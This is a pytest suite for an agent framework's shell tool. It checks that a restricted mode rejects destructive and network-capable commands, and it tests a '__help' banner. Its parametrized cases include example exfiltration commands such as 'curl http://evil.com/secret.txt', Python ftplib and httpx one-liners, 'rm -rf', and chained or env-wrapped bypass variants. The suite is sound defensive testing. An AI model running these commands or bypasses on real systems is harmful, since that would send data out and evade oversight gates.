#!/usr/bin/env python3
"""Tests for shell_cmd `__help` + restricted mode for system-invoked agents.

Covers, through public observables (``__help`` banner, tool-result rejection
category, approval/launch recorders):
- Restricted flag resolution (True/False, mock-pool safety).
- The SYNC hard-reject gate in ``ShellMixin.execute_shell_command`` (safe cmd passes, unsafe
  cmd rejected, approval never called).
- The ASYNC hard-reject gate in ``ShellCmd._launch_async`` (same pattern).
- The `__help` pseudo-command: sections, restricted vs normal banner, no justification.
- Control commands bypassing the restricted gate.

No LLM or network connections required.
"""

import re
from contextlib import contextmanager
from unittest.mock import MagicMock, patch

import pytest

from agent_cascade.operation_manager.shell import ShellMixin


# Rejection categories (observable effect, not copied production wording):
# generic unsafe, network-capable, and cd-outside-root are three distinct
# fail-closed outcomes; a result must match exactly one category.
def _assert_generic_rejection(result):
    assert result.startswith('REJECTED:'), result
    assert 'system agents' in result and 'Only read-only' in result, result
    assert 'Network access' not in result and 'resolves outside' not in result, result


def _assert_outside_rejection(result):
    assert result.startswith('REJECTED:'), result
    assert 'resolves outside' in result or 'permitted folders' in result, result


def _assert_network_rejection(result):
    assert result.startswith('REJECTED:'), result
    assert 'Network access' in result, result


def _help_banner(shell_cmd_tool, pool, agent_name):
    """Public observable of flag resolution: the __help banner category."""
    shell_cmd_tool.agent_pool = pool
    shell_cmd_tool.agent_name = agent_name
    return shell_cmd_tool.call('{"command": "__help"}')


@contextmanager
def _patch_popen():
    """Patch ``subprocess.Popen`` with a no-op fake so the sync path never spawns a real
    process. Yields the patcher; used only to prove which branch a command takes."""
    class _FakeProc:
        returncode = 0

        def wait(self, timeout=None):
            pass

    def _fake_popen(*a, **k):
        p = _FakeProc()
        p.stdout = iter([])
        p.stderr = iter([])
        return p

    with patch('subprocess.Popen', side_effect=_fake_popen):
        yield


def _make_instance(restricted):
    """Build a lightweight object standing in for an AgentInstance (only the flag matters)."""
    inst = MagicMock()
    inst.restricted_shell = restricted
    return inst


class _FakePool:
    """Minimal pool exposing only ``.instances`` — avoids MagicMock auto-attr pitfalls."""

    def __init__(self, instances=None):
        self.instances = dict(instances or {})


# ============================================================================
# Fixtures
# ============================================================================


@pytest.fixture
def shell_cmd_tool():
    from agent_cascade.tools.custom.shell_cmd import ShellCmd
    return ShellCmd()


# ============================================================================
# 4.1 Flag-resolution helpers
# ============================================================================


class TestIsRestrictedHelper:
    """Flag resolution observed through the __help banner (restricted vs normal).

    Degenerate pools (missing/None/non-dict instances, flagless instances, bare
    MagicMock pools) must all degrade to the normal banner, never restricted.
    """

    def test_shellcmd_restricted_true(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, _FakePool({'sec': _make_instance(True)}), 'sec')
        assert '[RESTRICTED MODE]' in result and '[NORMAL MODE]' not in result

    def test_shellcmd_not_restricted_false(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, _FakePool({'normal': _make_instance(False)}), 'normal')
        assert '[NORMAL MODE]' in result and '[RESTRICTED MODE]' not in result

    def test_shellcmd_unknown_name(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, _FakePool({'sec': _make_instance(True)}), 'does_not_exist')
        assert '[NORMAL MODE]' in result

    def test_shellcmd_no_agent_pool_attr(self, shell_cmd_tool):
        from agent_cascade.tools.custom.shell_cmd import ShellCmd
        tool = ShellCmd()
        del tool.agent_pool
        tool.agent_name = 'anything'
        result = tool.call('{"command": "__help"}')
        assert '[NORMAL MODE]' in result

    def test_shellcmd_none_pool(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, None, 'sec')
        assert '[NORMAL MODE]' in result

    def test_shellcmd_instance_without_flag_attr(self, shell_cmd_tool):
        pool = _FakePool({'old': MagicMock(spec=[])})
        result = _help_banner(shell_cmd_tool, pool, 'old')
        assert '[NORMAL MODE]' in result

    def test_bare_magicmock_pool_is_not_restricted(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, MagicMock(), 'test_agent')
        assert '[NORMAL MODE]' in result

    def test_mixin_bare_magicmock_pool_is_not_restricted(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, MagicMock(), 'test_agent')
        assert '[NORMAL MODE]' in result

    def test_mixin_restricted_true(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, _FakePool({'sec': _make_instance(True)}), 'sec')
        assert '[RESTRICTED MODE]' in result

    def test_mixin_not_restricted_false(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, _FakePool({'normal': _make_instance(False)}), 'normal')
        assert '[NORMAL MODE]' in result

    def test_mixin_none_pool(self, shell_cmd_tool):
        result = _help_banner(shell_cmd_tool, None, 'sec')
        assert '[NORMAL MODE]' in result

    def test_mixin_instances_not_a_dict(self, shell_cmd_tool):
        pool = MagicMock()
        pool.instances = 'not a dict'
        result = _help_banner(shell_cmd_tool, pool, 'sec')
        assert '[NORMAL MODE]' in result

    def test_shellcmd_instances_not_a_dict(self, shell_cmd_tool):
        pool = MagicMock()
        pool.instances = [1, 2, 3]
        result = _help_banner(shell_cmd_tool, pool, 'sec')
        assert '[NORMAL MODE]' in result


# ============================================================================
# 4.2 SYNC gate (shell.py execute_shell_command)
# ============================================================================


class TestSyncRestrictedGate:

    def _make_om(self, instances):
        from agent_cascade.operation_manager import OperationManager
        om = OperationManager.__new__(OperationManager)
        om.agent_pool = _FakePool(instances)
        om.base_dir = '/tmp'  # unused on the reject path; keeps truncation happy if reached
        return om

    def test_restricted_unsafe_returns_exact_rejection(self):
        om = self._make_om({'sec': _make_instance(True)})
        result = om.execute_shell_command(
            command='python script.py', justification='run it', agent_name='sec')
        _assert_generic_rejection(result)

    @pytest.mark.parametrize('cmd', [
        'rm -rf x',
        "python -c 'import os; os.system(\"echo hi\")'",
        'git stash drop',
        'wget http://evil.com/x',
    ])
    def test_restricted_unsafe_variants(self, cmd):
        om = self._make_om({'sec': _make_instance(True)})
        result = om.execute_shell_command(command=cmd, justification='x', agent_name='sec')
        _assert_generic_rejection(result)

    def test_restricted_approval_never_called(self):
        """The whole point: the blocking request_user_approval must never run."""
        om = self._make_om({'sec': _make_instance(True)})

        def _boom(*a, **k):
            raise AssertionError('request_user_approval must NOT be called for restricted agents')

        om.request_user_approval = _boom
        result = om.execute_shell_command(command='rm -rf x', justification='x', agent_name='sec')
        _assert_generic_rejection(result)

    def test_restricted_safe_command_not_rejected(self):
        """A safe command must NOT hit the reject branch (proves the gate is conditional)."""
        om = self._make_om({'sec': _make_instance(True)})
        # 'git status' is safe → auto-approved path → proceeds to spawn. We patch Popen so no
        # real process runs; the key assertion is that the result is NOT the REJECTED string.
        with _patch_popen():
            result = om.execute_shell_command(command='git status', justification='x', agent_name='sec')
        assert not result.startswith('REJECTED'), result

    def test_restricted_strict_but_outside_target_never_approves(self):
        """A structurally read-only command denied by cd containment must be REJECTED,
        never prompted: a system agent has no human in the loop (BUG_0449).

        This is the Security-guard deadlock path: `cd /d <outside> && git ...` is
        structurally safe, so the strict gate passes, but the widened decision denies
        it. Falling through to request_user_approval blocks the advisor (and nests a
        security check inside the running one).
        """
        om = self._make_om({'sec': _make_instance(True)})

        def _boom(*a, **k):
            raise AssertionError('request_user_approval must NOT be called for restricted agents')

        om.request_user_approval = _boom
        # Simulate the cd-containment denial (strict read-only command, not widened).
        om.evaluate_shell_command_safety = MagicMock(return_value=(False, []))
        result = om.execute_shell_command(command='git status', justification='x', agent_name='sec')
        _assert_outside_rejection(result)

    def test_non_restricted_unsafe_proceeds_to_approval(self):
        """Regression: a normal (non-restricted) agent still goes through the approval path."""
        om = self._make_om({'normal': _make_instance(False)})
        om.request_user_approval = MagicMock(return_value=(True, 'ok'))
        with _patch_popen():
            result = om.execute_shell_command(command='python script.py', justification='x', agent_name='normal')
        # Approval WAS consulted (this is unchanged normal behavior).
        om.request_user_approval.assert_called_once()
        assert not result.startswith('REJECTED'), result


# ============================================================================
# 4.3 ASYNC gate (shell_cmd.py _launch_async)
# ============================================================================


class TestAsyncRestrictedGate:

    def _wire(self, shell_cmd_tool, instances, tracker):
        pool = _FakePool(instances)
        pool._async_shell_tracker = tracker
        pool.llm_cfg = {}  # dict so .get('shell_char_limit', default) returns default
        om = MagicMock()
        om.request_user_approval.side_effect = AssertionError(
            'request_user_approval must NOT be called for restricted agents')
        pool.operation_manager = om
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'sec'
        return pool

    def test_restricted_unsafe_returns_exact_rejection(self, shell_cmd_tool):
        tracker = MagicMock()
        self._wire(shell_cmd_tool, {'sec': _make_instance(True)}, tracker)
        result = shell_cmd_tool._launch_async(
            agent_name='sec', command='python script.py', justification='x',
            cwd=None, timeout=None, heartbeat_interval=-1)
        _assert_generic_rejection(result)
        tracker.launch.assert_not_called()

    def test_restricted_unsafe_never_launches_or_approves(self, shell_cmd_tool):
        tracker = MagicMock()
        pool = self._wire(shell_cmd_tool, {'sec': _make_instance(True)}, tracker)
        result = shell_cmd_tool._launch_async(
            agent_name='sec', command='rm -rf x', justification='x',
            cwd=None, timeout=None, heartbeat_interval=-1)
        _assert_generic_rejection(result)
        tracker.launch.assert_not_called()
        pool.operation_manager.request_user_approval.assert_not_called()

    def test_restricted_safe_launches_normally(self, shell_cmd_tool):
        """A safe async command is auto-approved and launches (no rejection)."""
        tracker = MagicMock()
        # completed_early=True → returns a completion string without needing console/env.
        tracker.launch.return_value = (1, 12345, ['ok'], True, 0)
        self._wire(shell_cmd_tool, {'sec': _make_instance(True)}, tracker)
        result = shell_cmd_tool._launch_async(
            agent_name='sec', command='git log --oneline', justification='x',
            cwd=None, timeout=None, heartbeat_interval=-1)
        assert not result.startswith('REJECTED'), result
        tracker.launch.assert_called_once()

    def test_restricted_strict_but_outside_target_never_approves(self, shell_cmd_tool):
        """Async mirror of the sync fail-closed gate (BUG_0449): a strict read-only command
        denied by cd containment is REJECTED, never prompted."""
        tracker = MagicMock()
        pool = self._wire(shell_cmd_tool, {'sec': _make_instance(True)}, tracker)
        pool.operation_manager.evaluate_shell_command_safety.return_value = (False, [])
        result = shell_cmd_tool._launch_async(
            agent_name='sec', command='git status', justification='x',
            cwd=None, timeout=None, heartbeat_interval=-1)
        _assert_outside_rejection(result)
        tracker.launch.assert_not_called()
        pool.operation_manager.request_user_approval.assert_not_called()

    def test_control_command_bypasses_gate(self, shell_cmd_tool):
        """__status with a tool_id routes to control handling, never the restricted gate."""
        pool = _FakePool({'sec': _make_instance(True)})
        tracker = MagicMock()
        tracker.get_task.return_value = None  # no running task → "No running shell found"
        pool._async_shell_tracker = tracker
        pool.llm_cfg = {}
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'sec'

        result = shell_cmd_tool.call('{"command": "__status", "tool_id": 1}')
        # Control routing was used (not the restricted reject): the tracker's
        # status seam answered and its return value reached the caller.
        tracker.get_status.assert_called_once()
        assert result is tracker.get_status.return_value


# ============================================================================
# 4.4 `__help` pseudo-command
# ============================================================================


class TestHelpCommand:

    def test_help_normal_mode(self, shell_cmd_tool):
        pool = _FakePool({'normal': _make_instance(False)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'normal'
        result = shell_cmd_tool.call('{"command": "__help"}')  # no justification

        assert '[NORMAL MODE]' in result
        assert '[RESTRICTED MODE]' not in result
        lines = result.splitlines()
        assert lines and lines[0].startswith('shell_cmd'), lines[:1]
        # Section structure: many headed sections, representative entries from
        # each category present, without pinning production wording.
        headings = [ln for ln in lines if ln.rstrip().endswith(':')]
        assert len(headings) >= 8, headings
        for representative in ('ls', 'status', 'grep', '__status'):
            assert representative in result, f"representative entry missing: {representative!r}"

    def test_help_restricted_mode(self, shell_cmd_tool):
        pool = _FakePool({'sec': _make_instance(True)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'sec'
        result = shell_cmd_tool.call('{"command": "__help"}')

        assert '[RESTRICTED MODE]' in result
        assert '[NORMAL MODE]' not in result

    def test_help_has_no_section_counts(self, shell_cmd_tool):
        """__help section headers must NOT carry per-section counts."""
        pool = _FakePool({'normal': _make_instance(False)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'normal'
        result = shell_cmd_tool.call('{"command": "__help"}')

        assert 'Primary read-only commands:' in result
        assert not re.search(r': \(\d+\)\s*$', result, re.MULTILINE), result

    def test_help_lists_every_entry(self, shell_cmd_tool):
        """Every allow-list entry must appear in the output."""
        pool = _FakePool({'normal': _make_instance(False)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'normal'
        result = shell_cmd_tool.call('{"command": "__help"}')

        for cmd in ShellMixin._SAFE_PRIMARY_COMMANDS:
            assert cmd in result, f"primary command missing from help: {cmd!r}"
        for sub in ShellMixin._SAFE_GIT_SUBCOMMANDS:
            assert sub in result, f"git subcommand missing from help: {sub!r}"
        for filt in ShellMixin._SAFE_PIPE_COMMANDS:
            assert filt in result, f"pipe command missing from help: {filt!r}"
        for ctrl in ShellMixin._CONTROL_COMMANDS:
            assert ctrl in result, f"control command missing from help: {ctrl!r}"

    def test_help_sentinel_substrings(self, shell_cmd_tool):
        """Stable sentinel lines (guards against accidental reformatting)."""
        pool = _FakePool({'normal': _make_instance(False)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'normal'
        result = shell_cmd_tool.call('{"command": "__help"}')

        assert 'git stash: apply clear drop pop' in result
        assert '__heartbeat=N' in result

    def test_help_works_with_no_justification(self, shell_cmd_tool):
        """__help must not raise the justification-required error."""
        pool = _FakePool({'normal': _make_instance(False)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'normal'
        # Would raise ValueError('...justification is required...') if the branch were misplaced.
        result = shell_cmd_tool.call('{"command": "__help"}')
        assert isinstance(result, str) and result

    def test_help_takes_precedence_over_control_routing(self, shell_cmd_tool):
        """Even with a tool_id present, __help is returned (not control-handled)."""
        pool = _FakePool({'sec': _make_instance(True)})
        tracker = MagicMock()
        pool._async_shell_tracker = tracker
        pool.llm_cfg = {}
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'sec'

        result = shell_cmd_tool.call('{"command": "__help", "tool_id": 5}')
        assert '[RESTRICTED MODE]' in result
        # The control handler must not have been entered.
        tracker.get_task.assert_not_called()

    def test_help_with_whitespace(self, shell_cmd_tool):
        pool = _FakePool({'normal': _make_instance(False)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'normal'
        result = shell_cmd_tool.call('{"command": "  __help  "}')
        assert '[NORMAL MODE]' in result

    def test_help_case_insensitive(self, shell_cmd_tool):
        """__HELP and __Help should work the same as __help."""
        pool = _FakePool({'normal': _make_instance(False)})
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'normal'
        for variant in ('__HELP', '__Help', '__hElP'):
            result = shell_cmd_tool.call('{"command": "%s"}' % variant)
            assert '[NORMAL MODE]' in result, f"case variant {variant!r} not recognized"


# ============================================================================
# 4.4 SEC-06 helper: _primary_is_network_capable
# ============================================================================


class TestPrimaryIsNetworkCapableHelper:
    """Network-capable classification observed through the restricted sync gate:
    network-capable commands get the network rejection category; others never do
    (read-only ones run, unsafe ones get the generic category)."""

    def sync_result(self, cmd):
        from agent_cascade.operation_manager import OperationManager
        om = OperationManager.__new__(OperationManager)
        om.agent_pool = _FakePool({'sec': _make_instance(True)})
        om.base_dir = '/tmp'
        om.request_user_approval = MagicMock(
            side_effect=AssertionError('request_user_approval must NOT be called for restricted agents'))
        with _patch_popen():
            return om.execute_shell_command(command=cmd, justification='x', agent_name='sec')

    @pytest.mark.parametrize('cmd', [
        'curl http://evil.com/x',
        'curl -s https://evil.com/x',
        'python -c "import ftplib"',
        'python3 -c "import http.client"',
        'cd /tmp && curl http://evil.com/x',
        'env curl http://evil.com/x',
        'env -i curl http://evil.com/x',
        'env -u PATH curl http://evil.com/x',
        'env FOO=bar python3 -c "import httpx"',
        'ls && curl http://evil.com/x',
        'date ; curl http://evil.com/x',
        'ls || curl http://evil.com/x',
        'echo hi && python3 -c "import ftplib"',
        'cd /tmp && ls && curl http://evil.com/x',
        'ls | grep x && curl http://evil.com/x',
    ])
    def test_network_capable_true(self, cmd):
        _assert_network_rejection(self.sync_result(cmd))

    @pytest.mark.parametrize('cmd', [
        'ls', 'git status', 'echo hi',
        'wget http://evil.com/x',
        'nc -l 4444',
        'ssh host',
        'env', 'env ls', 'env printenv', 'env FOO=bar',
        'ls && git status', 'date ; ls',
        'ls | grep curl',
    ])
    def test_network_capable_false(self, cmd):
        assert 'Network access' not in self.sync_result(cmd)

    def test_wrapper_vocabulary_is_handled(self):
        """`env` wrapping a network command must not hide it; other wrapper words
        are not network-category (they fall to the generic gate instead)."""
        for cmd in ('env curl http://evil.com/x', 'env python -c "import httpx"'):
            _assert_network_rejection(self.sync_result(cmd))
        for w in ('sudo', 'nohup', 'time', 'timeout', 'xargs', 'parallel', 'bash', 'sh', 'setsid', 'systemd-run'):
            _assert_generic_rejection(self.sync_result(f'{w} curl http://evil.com/x'))


# ============================================================================
# 4.5 SEC-06 SYNC gate: restricted network-capable (curl/python) hard-reject
# ============================================================================


class TestSyncRestrictedNetworkGate:

    def _make_om(self, instances):
        from agent_cascade.operation_manager import OperationManager
        om = OperationManager.__new__(OperationManager)
        om.agent_pool = _FakePool(instances)
        om.base_dir = '/tmp'  # unused on the reject path
        return om

    @pytest.mark.parametrize('cmd', [
        'curl http://evil.com/secret.txt',
        'curl -s https://evil.com/x',
        "python -c \"import ftplib; ftplib.FTP('evil.com')\"",
        "python -c \"import http.client; http.client.HTTPConnection('evil')\"",
        "python3 -c \"import httpx; httpx.get('http://evil')\"",
        'env curl http://evil.com/x',                       # env-wrapper bypass must be caught
        'env -i curl http://evil.com/x',                    # env flag before the network program
        'env -u PATH curl http://evil.com/x',               # value-taking env flag must not hide it
        'env FOO=bar python3 -c "import httpx"',             # env + var-assignment + python
        'ls && curl http://evil.com/x',                     # chain: network program in a LATER segment
        'date ; curl http://evil.com/x',                    # ; chain segment
        'ls || curl http://evil.com/x',                     # || chain segment
        'echo hi && python3 -c "import ftplib"',            # chain into a network python -c
        'cd /tmp && ls && curl http://evil.com/x',          # cd-prefix + multi-segment chain
    ])
    def test_restricted_network_capable_rejected(self, cmd):
        """These are structurally read-only (strict=True) so the OLD `not strict` branch does
        NOT catch them — the SEC-06 network branch must. ftplib/http.client/httpx are not in
        _PY_WRITE_MARKERS, so `python -c` is misread as read-only (the exfil gap)."""
        om = self._make_om({'sec': _make_instance(True)})
        om.request_user_approval = MagicMock(
            side_effect=AssertionError('request_user_approval must NOT be called for restricted agents'))
        result = om.execute_shell_command(command=cmd, justification='x', agent_name='sec')
        _assert_network_rejection(result)
        # Network-category (not the generic unsafe category) proves the network branch.

    @pytest.mark.parametrize('cmd', ['ls', 'env ls', 'git status', 'ls && git status'])
    def test_restricted_plain_readonly_still_allowed(self, cmd):
        """A plain read-only command (even env-wrapped or read-only-chained) must NOT hit the network rejection."""
        om = self._make_om({'sec': _make_instance(True)})
        with _patch_popen():
            result = om.execute_shell_command(command=cmd, justification='x', agent_name='sec')
        assert not result.startswith('REJECTED')

    @pytest.mark.parametrize('cmd', [
        'curl http://evil.com/secret.txt',
        "python -c \"import ftplib; ftplib.FTP('evil.com')\"",
        'env curl http://evil.com/x',  # non-restricted: env-bypass stays auto-approved (role-scope)
        'ls && curl http://evil.com/x',  # non-restricted: chain bypass stays auto-approved (role-scope)
    ])
    def test_non_restricted_network_capable_still_auto_approved(self, cmd):
        """Behavior UNCHANGED for normal agents — the marker-set gap is closed ONLY for
        restricted agents. A normal agent's GET curl / ftplib snippet is still auto-approved
        (strict=True -> is_safe=True -> no approval prompt), proving the gate is role-scoped."""
        om = self._make_om({'normal': _make_instance(False)})
        om.request_user_approval = MagicMock(return_value=(True, 'ok'))
        with _patch_popen():
            result = om.execute_shell_command(command=cmd, justification='x', agent_name='normal')
        assert not result.startswith('REJECTED')
        om.request_user_approval.assert_not_called()


# ============================================================================
# 4.6 SEC-06 ASYNC gate: restricted network-capable hard-reject (mirror of 4.5)
# ============================================================================


class TestAsyncRestrictedNetworkGate:

    def _wire(self, shell_cmd_tool, instances, tracker):
        pool = _FakePool(instances)
        pool._async_shell_tracker = tracker
        pool.llm_cfg = {}
        om = MagicMock()
        om.request_user_approval.side_effect = AssertionError(
            'request_user_approval must NOT be called for restricted agents')
        pool.operation_manager = om
        shell_cmd_tool.agent_pool = pool
        shell_cmd_tool.agent_name = 'sec'
        return pool

    @pytest.mark.parametrize('cmd', [
        'curl http://evil.com/secret.txt',
        'python -c "import http.client"',
        'env curl http://evil.com/x',         # env-wrapper bypass caught on the async path too
        'ls && curl http://evil.com/x',       # chain bypass caught on the async path too
    ])
    def test_restricted_network_capable_rejected(self, shell_cmd_tool, cmd):
        tracker = MagicMock()
        pool = self._wire(shell_cmd_tool, {'sec': _make_instance(True)}, tracker)
        result = shell_cmd_tool._launch_async(
            agent_name='sec', command=cmd, justification='x',
            cwd=None, timeout=None, heartbeat_interval=-1)
        _assert_network_rejection(result)
        tracker.launch.assert_not_called()
        pool.operation_manager.request_user_approval.assert_not_called()

    def test_restricted_plain_readonly_launches(self, shell_cmd_tool):
        """Async parity control: a plain read-only command is NOT rejected and launches."""
        tracker = MagicMock()
        tracker.launch.return_value = (1, 12345, ['ok'], True, 0)
        self._wire(shell_cmd_tool, {'sec': _make_instance(True)}, tracker)
        result = shell_cmd_tool._launch_async(
            agent_name='sec', command='ls', justification='x',
            cwd=None, timeout=None, heartbeat_interval=-1)
        assert not result.startswith('REJECTED')
        tracker.launch.assert_called_once()

    @pytest.mark.parametrize('cmd', [
        'curl http://evil.com/secret.txt',
        'env curl http://evil.com/x',
        'ls && curl http://evil.com/x',
    ])
    def test_non_restricted_network_capable_auto_approves(self, shell_cmd_tool, cmd):
        """Async parity control: non-restricted behavior UNCHANGED — curl still auto-approves,
        launch proceeds, request_user_approval not consulted (proves the gate is role-scoped)."""
        tracker = MagicMock()
        tracker.launch.return_value = (1, 12345, ['ok'], True, 0)
        self._wire(shell_cmd_tool, {'normal': _make_instance(False)}, tracker)
        result = shell_cmd_tool._launch_async(
            agent_name='normal', command=cmd, justification='x',
            cwd=None, timeout=None, heartbeat_interval=-1)
        assert not result.startswith('REJECTED')
        tracker.launch.assert_called_once()


if __name__ == '__main__':
    import sys
    sys.exit(pytest.main([__file__, '-v']))
